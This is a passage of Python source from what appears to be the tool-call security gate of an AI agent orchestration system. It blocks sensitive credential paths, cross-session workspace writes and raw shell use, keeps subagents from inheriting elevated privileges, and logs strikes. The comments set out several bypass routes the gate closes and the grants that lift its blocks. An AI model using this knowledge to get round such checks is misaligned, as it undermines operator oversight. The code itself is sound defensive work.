                            # A DIFFERENT CAUSE WITH A DIFFERENT REMEDY, and it
                            # must not read as "you forgot to connect": the
                            # caller is authenticated, but the request carried no
                            # conversation claim, so the gate stamped an honest
                            # empty and there is no conductor to look up. The
                            # fix belongs in the CLIENT, not in another connect.
                            _why += (
                                " NOTE: this request carried an authenticated "
                                "principal but no conversation claim, so no host "
                                "session could be composed and there is no key to "
                                "bind under. Send the conversation claim in "
                                "params._meta. Refusing rather than substituting "
                                "the account-wide id or reading the global "
                                "binding -- either would cross a tenant boundary, "
                                "and one user is not one host session."
                            )
                        elif not _gate_hsid:
                            _why += (
                                " NOTE: no host session could be resolved for this "
                                "request at all, so there is no conductor to look "
                                "up -- refusing rather than reading the global "
                                "binding, which would cross a tenant boundary."
                            )
                    return _sec012_finalize(
                        ToolDecision(
                            allowed=False,
                            reason=_why,
                            blocked_by="managed_mode_inactive",
                        ),
                    )
            _sec012_trace.add(
                "managed_mode_gate",
                "pass",
                note="managed mode inactive but not AIDOCS project (or system/bootstrap tool)",
            )
            return _sec012_finalize(ToolDecision(allowed=True))

        _sec012_trace.add("managed_mode_gate", "pass")

        if tool_name.strip().lower() in SYSTEM_TOOLS:
            _sec012_trace.add("system_tools", "bypass")
            return _sec012_finalize(ToolDecision(allowed=True))

        # ─── SEC-004 (2026-04-23) path trust-zone enforcement ────────
        # Classify the target path BEFORE the external-path bypass
        # (which otherwise lets ANYTHING outside project through).
        # Sensitive external (SSH, AWS creds) → hard deny; unknown
        # external → deny with escalation hint; approved/internal
        # zones fall through to existing gate stack.
        try:
            raw_target = _extract_path(tool_input)
            if raw_target:
                from .path_trust_zone import PathTrustZone, classify_path

                # Read approved_external_roots from resolved effective
                # config. Inlined read (config resolve happens later
                # in check_tool) so we don't defer zone enforcement.
                try:
                    _effective_early = _effective()
                    _sec_cfg = (
                        _effective_early.get("security", {})
                        if isinstance(_effective_early, dict)
                        else {}
                    ) or (
                        _effective_early.get("gate", {})
                        if isinstance(_effective_early, dict)
                        else {}
                    )
                    _approved = _sec_cfg.get("approved_external_roots") or []
                    if not isinstance(_approved, list):
                        _approved = []
                except Exception:
                    _approved = []
                zone = classify_path(
                    raw_target,
                    project_root=project_root,
                    approved_external_roots=[str(r) for r in _approved if str(r).strip()],
                )
                session_id_for_event = str(managed.get("session_id") or "").strip()
                # #279 cross-session scratchpad WRITE isolation. #266 approved
                # the whole <TEMP>/claude/ subtree as APPROVED_EXTERNAL_WORKSPACE,
                # so a write there no longer hits the sensitive-zone block below —
                # but a write into a SIBLING session's <slug>/<uuid>/ subtree is a
                # context-poisoning vector (the sibling re-reads its own outputs as
                # trusted). Reads are already session-bound by the host-read rail;
                # mirror that binding here for write/mutating tools. Fires BEFORE
                # (and regardless of) the zone chain so it also catches the
                # APPROVED_EXTERNAL_WORKSPACE fall-through. Own-session writes and
                # non-session-uuid paths pass (helper returns False).
                _norm_tool = self._normalized_tool(tool_name)
                _is_write_family = (
                    _norm_tool in ("write", "edit", "notebookedit")
                    or _norm_tool in MUTATING_MCP_TOOLS
                )
                if _is_write_family:
                    try:
                        from .session_artifact import (
                            OWNERSHIP_FOREIGN,
                            OWNERSHIP_LAUNDERED,
                            OWNERSHIP_UNESTABLISHED,
                            session_workspace_write_verdict,
                        )

                        _ws_verdict = session_workspace_write_verdict(
                            raw_target,
                            host_session_ids=self._host_session_ids(
                                project_root,
                                session_id_for_event,
                            ),
                        )
                    except Exception:
                        _ws_verdict = "unavailable"
                    # #672 C.3 — the WRITE-side counterpart of the read fix.
                    # MEASURED, not assumed: this detector was NEVER fail-open
                    # in production. `_host_session_ids` always prepends the
                    # AIDOCS session SLUG, so the id bag is non-empty even when
                    # no harness uuid is known; the old boolean therefore
                    # skipped its emptiness guard, compared the path uuid
                    # against a set holding nothing comparable, and returned
                    # True for EVERY workspace write — including the caller's
                    # OWN — while telling it the path was "ANOTHER session's".
                    # The BLOCK was correct ("unknown is not a pass"); the
                    # stated FACT was fabricated. So unestablished keeps
                    # refusing (nothing loosens, per #279) and gets its own
                    # blocked_by + message; `foreign` now means PROVEN foreign:
                    # a usable uuid existed and did not match.
                    if _ws_verdict == OWNERSHIP_UNESTABLISHED:
                        _sec012_trace.add(
                            "cross_session_scratchpad",
                            "block",
                            path=raw_target,
                            note="ownership unestablished (no usable host uuid)",
                        )
                        self._record_event(
                            project_root,
                            "cross_session_scratchpad_block",
                            tool_name,
                            "blocked",
                            session_id=session_id_for_event,
                            reason=f"workspace ownership unestablished: {raw_target}",
                        )
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=False,
                                reason=(
                                    f"Write blocked: `{raw_target}` is inside the "
                                    "managed per-session workspace "
                                    "(<TEMP>/claude/<slug>/<session-uuid>/) and "
                                    "AIDOCS could not establish who owns it: no "
                                    "harness session UUID is recorded for this "
                                    "session. This is NOT a finding that the path "
                                    "belongs to another session — ownership could "
                                    "not be checked either way, and an unproven "
                                    "write into this tree is refused because a "
                                    "sibling session re-reads its own workspace as "
                                    "trusted (#279). Owning UUIDs are stamped from "
                                    "the Claude Code hook payload, so if the hooks "
                                    "are not reaching AIDOCS nothing here is "
                                    "writable. Next: write under the project tree "
                                    "or your own scratchpad instead, or restore the "
                                    "hook path. If identity SHOULD be known here, "
                                    "file it: ai_backlog(mode='add', "
                                    "tags=['false-positive'], "
                                    "content='rule_id=cross_session_scratchpad "
                                    f"ownership unestablished for {raw_target}')."
                                ),
                                blocked_by="cross_session_scratchpad_unestablished",
                            ),
                        )
                    if _ws_verdict == OWNERSHIP_LAUNDERED:
                        _sec012_trace.add(
                            "cross_session_scratchpad",
                            "block",
                            path=raw_target,
                            note="path-laundering inside the session workspace",
                        )
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=False,
                                reason=(
                                    f"Write blocked: `{raw_target}` reaches into the "
                                    "managed per-session workspace through a `..` "
                                    "segment, so which session it lands in cannot be "
                                    "read off the path. Path-laundering is refused "
                                    "regardless of ownership. Next: write to the "
                                    "real, fully-resolved path."
                                ),
                                blocked_by="cross_session_scratchpad_laundered",
                            ),
                        )
                    if _ws_verdict == OWNERSHIP_FOREIGN:
                        _sec012_trace.add(
                            "cross_session_scratchpad",
                            "block",
                            path=raw_target,
                        )
                        self._record_event(
                            project_root,
                            "cross_session_scratchpad_block",
                            tool_name,
                            "blocked",
                            session_id=session_id_for_event,
                            reason=f"foreign session workspace: {raw_target}",
                        )
                        _sv = self._security_strike(
                            project_root,
                            session_id_for_event,
                            "cross_session_scratchpad",
                            tool_name,
                            raw_target,
                        )
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=False,
                                reason=self._augment_reason(
                                    f"Path `{raw_target}` is inside ANOTHER "
                                    "session's scratchpad/task workspace "
                                    "(<TEMP>/claude/<slug>/<other-session-uuid>/). "
                                    "A session may only write under its OWN "
                                    "session dir — cross-session writes are "
                                    "refused (context-poisoning guard, #279).",
                                    _sv,
                                ),
                                blocked_by="cross_session_scratchpad",
                            ),
                        )
                
                if zone == PathTrustZone.BLOCKED_SENSITIVE_EXTERNAL:
                    # Carve-out: THIS session's own task/deploy output lives
                    # under <TEMP>/claude/<slug>/<uuid>/tasks/ — i.e. under
                    # AppData, which the zone classifier flags sensitive. For a
                    # READ-family tool, if the path is the current session's
                    # FRESH task artifact (bound to project + session-UUID +
                    # freshness), it is the agent's OWN output, not a secret —
                    # let the read proceed (it still flows through the canonical
                    # host-read law below). Everything else under a sensitive
                    # home dir stays hard-blocked + strikes (no carve-out for
                    # writes, other sessions, other projects, stale, or secrets).
                    _task_read_ok = False
                    if self._normalized_tool(tool_name) in ("read", "grep", "glob"):
                        try:
                            from .session_artifact import is_session_task_artifact

                            _task_read_ok = is_session_task_artifact(
                                raw_target,
                                project_root=project_root,
                                host_session_ids=self._host_session_ids(
                                    project_root,
                                    session_id_for_event,
                                ),
                            )
                        except Exception:
                            _task_read_ok = False
                    if not _task_read_ok:
                        _sec012_trace.add(
                            "sec004_path_zone",
                            "block",
                            zone=str(zone),
                            path=raw_target,
                        )
                        self._record_event(
                            project_root,
                            "path_zone_block",
                            tool_name,
                            "blocked",
                            session_id=session_id_for_event,
                            reason=f"sensitive: {raw_target}",
                        )
                        _sv = self._security_strike(
                            project_root,
                            session_id_for_event,
                            "blocked_sensitive_external",
                            tool_name,
                            raw_target,
                        )
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=False,
                                reason=self._augment_reason(
                                    f"Path `{raw_target}` is in a sensitive "
                                    "zone (SSH/cloud creds/home config). Hard "
                                    "block — operator cannot lift via prompt.",
                                    _sv,
                                ),
                                blocked_by="sensitive_path_blocked",
                            ),
                        )
                    _sec012_trace.add(
                        "sec004_path_zone",
                        "pass",
                        zone=str(zone),
                        path=raw_target,
                        note="session_task_artifact",
                    )
                if zone == PathTrustZone.UNKNOWN_EXTERNAL:
                    # One-law goal 2026-05-20: for normal-host Read the
                    # canonical host-read law owns the external decision.
                    # A path recorded as a session artifact (or under an
                    # approved root) and non-sensitive is readable — the
                    # PathTrustZone classifier doesn't know about
                    # session_artifact_paths, so consult host_read_decision
                    # BEFORE blocking. (Sensitive external already
                    # hard-blocked above; host_read_decision also refuses
                    # secrets, so this can never open one.)
                    _read_artifact_ok = False
                    if self._normalized_tool(tool_name) == "read":
                        try:
                            from .access_gate import host_read_decision

                            _sid = str(managed.get("session_id") or "").strip()
                            _st = self.hub.query_gate.get(project_root, _sid) if _sid else {}
                            _gs = dict(_st) if isinstance(_st, dict) else {}
                            _gs["project_root"] = str(project_root)
                            _gs["approved_external_roots"] = [
                                str(r) for r in _approved if str(r).strip()
                            ]
                            _gs["host_session_ids"] = self._host_session_ids(
                                project_root,
                                _sid,
                            )
                            _read_artifact_ok = host_read_decision(
                                _gs,
                                raw_target,
                            ).allowed
                        except Exception:
                            _read_artifact_ok = False
                    # ai_read_jsonl exists to read Claude Code transcripts
                    # (~/.claude/projects/<slug>/*.jsonl). Least-privilege
                    # carve-out: ONLY the read-only TRANSCRIPT_READ_TOOLS, ONLY
                    # a <owned-host-uuid>.jsonl directly under THIS bound
                    # project's slug dir, canonical paths compared (no
                    # traversal/link escape). The slug is lossy, so identity is
                    # the OWNED host-uuid chain computed HERE and passed in (no
                    # usable uuid -> fail closed). Other projects, ~/.claude
                    # credentials/settings and every other tool stay refused.
                    if not _read_artifact_ok:
                        try:
                            from .host_transcript import (
                                TRANSCRIPT_READ_TOOLS,
                                is_own_project_transcript,
                            )

                            if self._normalized_tool(tool_name) in TRANSCRIPT_READ_TOOLS:
                                _read_artifact_ok = is_own_project_transcript(
                                    raw_target,
                                    project_root=project_root,
                                    owned_session_ids=self._host_session_ids(
                                        project_root,
                                        session_id_for_event,
                                    ),
                                )
                        except Exception:
                            _read_artifact_ok = False
                    if not _read_artifact_ok:
                        _sec012_trace.add(
                            "sec004_path_zone",
                            "block",
                            zone=str(zone),
                            path=raw_target,
                        )
                        self._record_event(
                            project_root,
                            "path_zone_block",
                            tool_name,
                            "blocked",
                            session_id=session_id_for_event,
                            reason=f"unknown_external: {raw_target}",
                        )
                        _sv = self._security_strike(
                            project_root,
                            session_id_for_event,
                            "unknown_external",
                            tool_name,
                            raw_target,
                        )
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=False,
                                reason=self._augment_reason(
                                    f"Path `{raw_target}` is outside project "
                                    "root and not in approved_external_roots. "
                                    "Add to security.approved_external_roots "
                                    "(dashboard) or request admin escalation.",
                                    _sv,
                                ),
                                blocked_by="unknown_external_path",
                            ),
                        )
                    _sec012_trace.add(
                        "sec004_path_zone",
                        "pass",
                        zone=str(zone),
                        path=raw_target,
                        note="host_read_artifact_allow",
                    )
                _sec012_trace.add(
                    "sec004_path_zone",
                    "pass",
                    zone=str(zone),
                    path=raw_target,
                )
        except Exception:
            # Classifier failure must not crash the gate — fall
            # through to existing rules. Visible via SEC-014 cleanup.
            _sec012_trace.add("sec004_path_zone", "skip", reason="classifier_error")

        # External path bypass — files outside the project skip the raw tool gate
        # (infrastructure protection and judge still run)
        target_path = _extract_path(tool_input).replace("\\", "/")
        if target_path:
            try:
                target_obj = Path(target_path)
                if target_obj.is_absolute():
                    resolved_target = target_obj.resolve()
                    resolved_root = project_root.resolve()
                    if not str(resolved_target).startswith(str(resolved_root)):
                        # Outside project — allow raw tools, but still run judge for bash
                        if tool_name.lower() == "bash":
                            from .heuristic_judge import evaluate_tool_call

                            judge = evaluate_tool_call(
                                tool_name,
                                tool_input,
                                project_root=project_root,
                            )
                            if judge.should_block:
                                top = judge.verdicts[0]
                                _sec012_trace.add(
                                    "heuristic_judge",
                                    "block",
                                    rule_id=str(getattr(top, "rule_id", "") or ""),
                                    risk=str(getattr(top, "risk", "") or ""),
                                )
                                return _sec012_finalize(
                                    ToolDecision(
                                        allowed=False,
                                        reason=f"Risk assessment: {top.description}"
                                        + (f" {top.recommendation}" if top.recommendation else ""),
                                        blocked_by="heuristic_judge",
                                    ),
                                )
                            _sec012_trace.add(
                                "heuristic_judge",
                                "pass",
                                note="external_path_bypass",
                            )
                        # One-law goal 2026-05-20: normal-host Read of an
                        # outside-project path must still obey the canonical
                        # host-read law. The blanket bypass would otherwise
                        # open a sensitive external file that PathTrustZone
                        # did not classify (its sensitive set is narrower than
                        # host_read_decision's). Route read through the law;
                        # allow only on a positive host-read allow.
                        if self._normalized_tool(tool_name) == "read":
                            from .access_gate import host_read_decision

                            _sid = str(managed.get("session_id") or "").strip()
                            try:
                                _st = self.hub.query_gate.get(project_root, _sid) if _sid else {}
                            except Exception:
                                _st = {}
                            _gs = dict(_st) if isinstance(_st, dict) else {}
                            _gs["project_root"] = str(project_root)
                            _gs["host_session_ids"] = self._host_session_ids(
                                project_root,
                                _sid,
                            )
                            try:
                                _eff = _effective()
                                _sc = (
                                    _eff.get("security", {}) if isinstance(_eff, dict) else {}
                                ) or {}
                                _rts = _sc.get("approved_external_roots") or []
                                if isinstance(_rts, list):
                                    _gs["approved_external_roots"] = [
                                        str(r) for r in _rts if str(r).strip()
                                    ]
                            except Exception:
                                pass
                            _hr = host_read_decision(_gs, target_path)
                            if not _hr.allowed:
                                _sec012_trace.add(
                                    "external_path_bypass",
                                    "block",
                                    path=str(resolved_target),
                                    level=_hr.level,
                                )
                                _sid_hr = str(managed.get("session_id") or "").strip()
                                self._record_event(
                                    project_root,
                                    "raw_tool_block",
                                    tool_name,
                                    "blocked",
                                    session_id=_sid_hr,
                                    reason=_hr.reason,
                                )
                                _hr_family = (
                                    "blocked_sensitive_external"
                                    if _hr.level == "sensitive_file_protection"
                                    else "unknown_external"
                                )
                                _sv = self._security_strike(
                                    project_root,
                                    _sid_hr,
                                    _hr_family,
                                    tool_name,
                                    target_path,
                                )
                                return _sec012_finalize(
                                    ToolDecision(
                                        allowed=False,
                                        reason=self._augment_reason(
                                            _hr.reason
                                            or "Host read refused by AIDOCS read policy.",
                                            _sv,
                                        ),
                                        blocked_by="host_read",
                                    ),
                                )
                            _sec012_trace.add(
                                "external_path_bypass",
                                "bypass",
                                path=str(resolved_target),
                                note="host_read_external_allow",
                            )
                            return _sec012_finalize(ToolDecision(allowed=True))
                        _sec012_trace.add(
                            "external_path_bypass",
                            "bypass",
                            path=str(resolved_target),
                        )
                        return _sec012_finalize(ToolDecision(allowed=True))
            except Exception:
                pass

        session_id = str(managed.get("session_id") or "").strip()
        _note_bash_session(session_id)

        # Test-retry mutation witness preimages are NOT taken here: check_tool has
        # no host tool_use_id, and an uncorrelated snapshot can be consumed by the
        # wrong invocation (r0b 903db95a). LifecycleService.on_pre_tool_use_edit_
        # preimage records them from the PreToolUse payload instead.

        # Resolve config early so tier-0 gates (edit-redirect, test-retry)
        # can read operator-set keys before any other gate runs.
        effective = _effective()
        dev_config = effective.get("dev", {}) if isinstance(effective, dict) else {}
        # Config section renamed 2026-04-22: `gate.*` → `security.*`.
        # Read from the new key; fall back to legacy key so TOML files
        # that still have a [gate] block (pre-migration) keep working
        # until the operator re-exports.
        gate_config = (effective.get("security", {}) if isinstance(effective, dict) else {}) or (
            effective.get("gate", {}) if isinstance(effective, dict) else {}
        )
        agents_config = effective.get("agents", {}) if isinstance(effective, dict) else {}

        # ─── Self-approve confirm lift (#39) ────────────────────────
        # If the operator just confirmed this EXACT action via the freeze
        # phrase, a single-use confirm grant is waiting. Consume it here,
        # before any deny/confirmable evaluation, so the identical retry
        # passes exactly once. A different command or a spent grant finds
        # nothing and falls through to the normal gate (re-freeze) — no
        # loop, no broad lift (the grant is bound to this fingerprint).
        # Runs BEFORE _sec003_match_and_consume so its additive-only
        # match cannot swallow the confirm grant on the lifting attempt.
        _confirm_tool = tool_name.strip().lower()
        for _pfx in ("mcp__aidocs__", "mcp__"):
            if _confirm_tool.startswith(_pfx):
                _confirm_tool = _confirm_tool[len(_pfx) :]
                break
        if session_id and _confirm_tool in ("bash", "ai_run"):
            try:
                from .freeze_service import consume_confirm_grant_if_matching

                if consume_confirm_grant_if_matching(
                    project_root,
                    session_id=session_id,
                    tool_name=tool_name,
                    tool_input=tool_input or {},
                ):
                    self._note_bash_decision(
                        project_root,
                        session_id,
                        str((tool_input or {}).get("command", "")),
                        "allow",
                        "self-approve confirm grant consumed (retry-once)",
                    )
                    _sec012_trace.add("confirm_grant_lift", "bypass")
                    return _sec012_finalize(
                        ToolDecision(
                            allowed=True,
                            advisory="Operator-confirmed action — single-use "
                            "approval consumed; this retry passes once.",
                        ),
                    )
            except Exception:
                _sec012_trace.add("confirm_grant_lift", "skip", reason="lift_error")

        # ─── SEC-003 (2026-04-23) match-and-consume ─────────────────
        # At tool-call time, check whether any pending admin-approved
        # grant binds to the attempted action (tool + path + task_id
        # + optional command_hash). Consume on match.
        #
        # Fires BEFORE tier-0 redirects so the attempt registers even
        # when the action would later be blocked — spec says "consume
        # only when matching action attempted," and attempt = agent
        # called the tool. A match here records that the approval was
        # used for this attempt. Whether the attempt SUCCEEDS is a
        # separate question handled by downstream gates.
        #
        # This is additive-only: we NEVER change the downstream
        # decision here; consume just records the match. The legacy
        # escalation_hook.check_live_grant_or_bubble path still
        # governs whether the grant's permission lifts any block —
        # that wiring is untouched to avoid re-entering the SEC-003
        # scope-lift territory that's out of spec.
        try:
            self._sec003_match_and_consume(
                project_root=project_root,
                session_id=session_id,
                tool_name=tool_name,
                tool_input=tool_input or {},
            )
            _sec012_trace.add("sec003_match_consume", "pass")
        except Exception:
            _sec012_trace.add("sec003_match_consume", "skip", reason="consume_error")

        # Tier-0 edit-redirect: fires before user_granted, dev_mode, and
        # gate_enforce bypass paths. Raw edits would silently stale the
        # AIDOCS index and break inter-lane consistency. Unblock only
        # via dashboard-set `security.allow_raw_edits` — NLP grants are not
        # accepted because "edit" is an everyday verb.
        allow_raw_edits = bool(gate_config.get("allow_raw_edits", False))
        edit_redirect = AccessGate.check_edit_redirect(
            GateContext(
                managed=_managed_gate,
                session_id=session_id,
                dev_mode=False,
                allow_config_edit=False,
                gate_enforce=True,
                gate_state={},
            ),
            tool_name,
            allow_raw_edits=allow_raw_edits,
            tool_input=tool_input,
            project_root=project_root,
        )
        if edit_redirect.advisory:
            _sec012_trace.add(
                "tier0_edit_redirect",
                "bypass",
                reason="operator_unblock",
            )
            self._record_event(
                project_root,
                "edit_redirect_unblocked",
                tool_name,
                "observed",
                session_id=session_id,
                reason="operator unblock via security.allow_raw_edits",
            )
        elif not edit_redirect.allowed:
            _sec012_trace.add(
                "tier0_edit_redirect",
                "block",
                reason=str(edit_redirect.reason or ""),
            )
            self._record_event(
                project_root,
                "edit_redirect_block",
                tool_name,
                "blocked",
                session_id=session_id,
                reason=edit_redirect.reason,
            )
            return _sec012_finalize(
                ToolDecision(
                    allowed=False,
                    reason=edit_redirect.reason
                    or f"Tool `{tool_name}` blocked by tier-0 edit redirect.",
                    blocked_by="tier0_edit_redirect",
                ),
            )
        else:
            _sec012_trace.add("tier0_edit_redirect", "pass")

        # User-intent grant: lifts raw-tool blocks for this turn but does
        # NOT bypass the destructive-command guards below (bash denylist
        # + allowlist + heuristic judge). Computed BEFORE tier-0
        # raw-shell so "I allow bash" can unblock raw Bash when ai_run
        # can't run the command (test retry loop, etc.). Deny/judge
        # still fire downstream so destructive commands stay blocked.
        user_granted = False
        if session_id:
            user_intent_tools = self.hub.query_gate.get_user_intent_tools(project_root, session_id)
            if tool_name.lower() in user_intent_tools:
                user_granted = True
        # 2026-04-25: sticky_grant_activated event emission removed.
        # Sticky grants are persistent state, not per-turn events;
        # there is no clean "activation moment" worth a dedicated
        # event_kind. Forensic question "this tool ran while sticky
        # X was active" is reconstructable from the existing tool_call
        # audit chain joined with active_grants_for_session at the
        # observed_at timestamp. See .MEMORY/system/security-gates.md
        # section 8 (audit emission) for the full event taxonomy.
        _sec012_trace.add(
            "user_intent_tools",
            "bypass" if user_granted else "pass",
            granted=user_granted,
        )

        # Tier-0 raw-shell redirect — raw Bash routes around ai_run's
        # journal audit trail. Two unblock paths:
        #   - security.allow_raw_shell dashboard flag (persistent).
        #   - user_granted (per-turn "I allow bash" NLP grant).
        # Both return advisory=True so the bypass is recorded in the
        # event stream; bash_policy + judge still fire downstream.
        allow_raw_shell = bool(gate_config.get("allow_raw_shell", False))
        # AIDOCS shell provider lock — Batch B deprecation (canonical
        # 2026-05-23, lands the behavior change flagged in Batch A
        # 2026-04-29). security.allow_raw_shell is now IGNORED in managed
        # AIDOCS sessions per the shell-provider-lock invariant: host-
        # native shell stays T0-blocked regardless of the flag, and the
        # supported native path is Governed Bash (ai_run remains the
        # canonical fallback). When the deprecated flag is set True in a
        # managed session we neutralize it (force False) and emit a
        # deprecated_setting_used event redirecting to Governed Bash so
        # operators see it in the dashboard event feed.
        if allow_raw_shell and _managed_gate:
            allow_raw_shell = False  # Batch B: the flag no longer unblocks
            try:
                self.hub.execution.record_event(
                    project_root,
                    event_kind="deprecated_setting_used",
                    source_kind="agent_orchestrator.check_tool",
                    session_id=session_id or None,
                    capability_name="security.allow_raw_shell",
                    action_kind="config_read",
                    target_entity="security.allow_raw_shell",
                    status="ignored",
                    payload={
                        "setting": "security.allow_raw_shell",
                        "value": True,
                        "managed_mode": True,
                        "ignored": True,
                        "deprecation_message": (
                            "security.allow_raw_shell is DEPRECATED and is "
                            "now ignored in managed AIDOCS sessions. Host-"
                            "native shell tools remain T0-blocked. For "
                            "governed native shell use Governed Bash "
                            "(`aidocs governed-bash-enable`); otherwise use "
                            "ai_run with the Bash provider."
                        ),
                    },
                )
            except Exception:
                pass
        raw_shell = AccessGate.check_raw_shell(
            GateContext(
                managed=_managed_gate,
                session_id=session_id,
                dev_mode=False,
                allow_config_edit=False,
                gate_enforce=True,
                gate_state={},
            ),
            tool_name,
            allow_raw_shell=allow_raw_shell,
            user_granted=user_granted,
        )
        if raw_shell.advisory:
            bypass_reason = (
                "operator unblock via security.allow_raw_shell"
                if raw_shell.level == "raw_shell_operator_unblocked"
                else "per-turn user_intent grant"
            )
            _sec012_trace.add(
                "tier0_raw_shell",
                "bypass",
                reason=raw_shell.level,
            )
            self._record_event(
                project_root,
                "raw_shell_unblocked",
                tool_name,
                "observed",
                session_id=session_id,
                reason=bypass_reason,
            )
        elif not raw_shell.allowed:
            _sec012_trace.add(
                "tier0_raw_shell",
                "block",
                reason=str(raw_shell.reason or ""),
            )
            self._record_event(
                project_root,
                "raw_shell_block",
                tool_name,
                "blocked",
                session_id=session_id,
                reason=raw_shell.reason,
            )
            _sv = self._security_strike(
                project_root,
                session_id,
                "raw_shell_t0",
                tool_name,
                str((tool_input or {}).get("command", "")),
            )
            return _sec012_finalize(
                ToolDecision(
                    allowed=False,
                    reason=self._augment_reason(
                        raw_shell.reason
                        or f"Tool `{tool_name}` blocked by tier-0 raw-shell redirect.",
                        _sv,
                    ),
                    blocked_by="tier0_raw_shell",
                ),
            )
        else:
            _sec012_trace.add("tier0_raw_shell", "pass")

        # Tool policies
        from .tool_policy import evaluate_tool as _eval_policy

        policy = _eval_policy(project_root, tool_name)
        if policy.blocked:
            _sec012_trace.add(
                "tool_policy",
                "block",
                reason=str(policy.reason or ""),
            )
            self._record_event(
                project_root,
                "tool_policy_block",
                tool_name,
                "blocked",
                session_id=session_id,
                reason=policy.reason,
            )
            return _sec012_finalize(
                ToolDecision(
                    allowed=False,
                    reason=policy.reason or f"Tool `{tool_name}` blocked by project policy.",
                    blocked_by="tool_policy",
                ),
            )
        _sec012_trace.add("tool_policy", "pass")

        # PRIVILEGE ISOLATION (hardened 2026-05-19): lane agents AND
        # subagents never receive conductor dev_mode. Detection now
        # uses THREE independent signals so a Task-dispatched subagent
        # whose session_query_gate has no current_lane_id (the lane
        # is on the conductor's row, not the worker's) is still caught:
        #
        #   1. ``current_lane_id`` on the caller's session_query_gate
        #      row — catches lane agents whose gate has been stamped.
        #   2. ``principal_type='subagent'`` from IdentityResolver,
        #      keyed off AIDOCS_EXPERT_LANE_ID in the worker's env.
        #      Unambiguous: a process spawned with the lane-worker env
        #      is a subagent regardless of its own gate state.
        #   3. ``is_sub_agent_latched()`` runtime flag set by
        #      auto_bind_lane_worker_managed_mode. One-way latch the
        #      worker process cannot clear.
        #
        # ANY of the three triggers privilege-down. Pre-fix only signal
        # #1 was checked, so subagents whose gate row didn't carry the
        # lane id inherited conductor dev_mode — exactly the bugs.md
        # "CRITICAL: dev_mode leaks to subagents" finding.
        is_lane_agent = False
        is_subagent_principal = False
        is_subagent_latched = False
        current_lane_id = ""
        if session_id:
            gate_state = self.hub.query_gate.get(project_root, session_id)
            current_lane_id = str(gate_state.get("current_lane_id") or "").strip()
            is_lane_agent = bool(current_lane_id)
        try:
            from .identity_resolver import current_user

            _uid, _email, principal_type = current_user(project_root)
            is_subagent_principal = principal_type == "subagent"
        except Exception:
            is_subagent_principal = False
        try:
            from .protected_file_runtime import is_sub_agent_latched

            is_subagent_latched = bool(is_sub_agent_latched())
        except Exception:
            is_subagent_latched = False
        is_privileged_caller = not (is_lane_agent or is_subagent_principal or is_subagent_latched)

        # Test-retry reset is NOT written here. check_tool runs BEFORE the
        # tool executes, so an edit attempt that is refused, fails or never
        # runs would otherwise unlock reruns (r0b, 5459d39a8). Resets come
        # only from post-execution evidence: tool_edit_completed/applied
        # (conductor, _count_test_invocations_since_reset) and
        # record_edit_outcome on PostToolUse (lane-scoped).
        # Both doors require a byte-level mutation witness; the preimage is
        # snapshotted right after session resolution above.

        # dev_mode (unlocks AIDOCS source editing) is DERIVED authority
        # (2026-06-12): a dev-flavor install AND project_root IS the
        # canonical AIDOCS source repo. No `dev.dev_mode` config flag and
        # no caller-privilege gate — on a contributor build EVERY agent
        # (conductor or spawned subagent/lane worker) may edit the source,
        # because that IS the dev workflow. A solo/corpo install, or any
        # project that merely uses AIDOCS, can never unlock it.
        from .enforcement import dev_mode_authorized as _dev_mode_authorized

        dev_mode = _dev_mode_authorized(project_root)
        allow_config_edit = (
            bool(dev_config.get("allow_config_edit", False)) and is_privileged_caller
        )
        gate_enforce = bool(gate_config.get("enforce", True))
        allow_subagents = bool(agents_config.get("allow_subagents", False))

        # Raw tool gate — skipped when the user explicitly granted this tool.
        # Pass the resolved gate_state so the discovery-grant branch in
        # check_raw_tool can lift the block for read-only tools whose
        # target path is in known_exact_paths or lane_exact_paths
        # (canonical 2026-04-30: post-discovery raw read is the natural
        # follow-up flow, especially on hosts like OpenCode where the
        # agent's primary read surface IS the raw `read` tool). Pre-fix
        # this passed gate_state={} so the discovery branch never fired.
        if not user_granted:
            # Inject project_root so the canonical host-read law can
            # relativize absolute in-project paths (host_read_decision
            # otherwise treats any absolute path as external).
            _raw_gate_state = dict(gate_state) if session_id else {}
            _raw_gate_state["project_root"] = str(project_root)
            raw = AccessGate.check_raw_tool(
                GateContext(
                    managed=True,
                    session_id=session_id,
                    dev_mode=dev_mode,
                    allow_config_edit=allow_config_edit,
                    gate_enforce=gate_enforce,
                    gate_state=_raw_gate_state,
                ),
                tool_name,
                allow_subagents=allow_subagents,
                tool_input=tool_input,
            )
            if not raw.allowed:
                _sec012_trace.add(
                    "raw_tool_gate",
                    "block",
                    reason=str(raw.reason or ""),
                )
                # #489: forensic-only (readers: denial_tier_stats dashboards /
                # health score, worker-result summary). The strike below is its
                # own synchronous event kind and is NOT deferred.
                self._record_event_behind(
                    project_root,
                    "raw_tool_block",
                    tool_name,
                    "blocked",
                    session_id=session_id,
                    reason=raw.reason,
                )
                # Strike only the genuinely security-relevant raw-tool block:
                # a raw read of a SECRET path (sensitive_file_protection).
                # Discovery nudges (indexed_file_gate / read_gate) and the
                # generic managed-mode reroute are workflow guidance, not
                # hostile attempts, so they do NOT increment.
                _raw_sv = None
                if raw.level == "sensitive_file_protection":
                    _raw_sv = self._security_strike(
                        project_root,
                        session_id,
                        "sensitive_file_protection",
                        tool_name,
                        _extract_path(tool_input or {}),
                    )
                return _sec012_finalize(
                    ToolDecision(
                        allowed=False,
                        reason=self._augment_reason(
                            raw.reason or "Blocked by AIDOCS managed mode.",
                            _raw_sv,
                        ),
                        blocked_by="raw_tool",
                    ),
                )
            _sec012_trace.add("raw_tool_gate", "pass")
        else:
            _sec012_trace.add("raw_tool_gate", "bypass", reason="user_intent_tool")

        # Lane tool enforcement — restrict tools when a conductor lane is active
        if is_lane_agent:
            lane_check = AccessGate.check_lane_tool(
                GateContext(
                    managed=True,
                    session_id=session_id,
                    dev_mode=dev_mode,
                    allow_config_edit=allow_config_edit,
                    gate_enforce=gate_enforce,
                    gate_state=gate_state,
                ),
                tool_name,
            )
            if not lane_check.allowed:
                _sec012_trace.add(
                    "lane_comms",
                    "block",
                    reason=str(lane_check.reason or ""),
                    lane_id=current_lane_id,
                )
                self._record_event(
                    project_root,
                    "lane_tool_block",
                    tool_name,
                    "blocked",
                    session_id=session_id,
                    reason=lane_check.reason,
                )
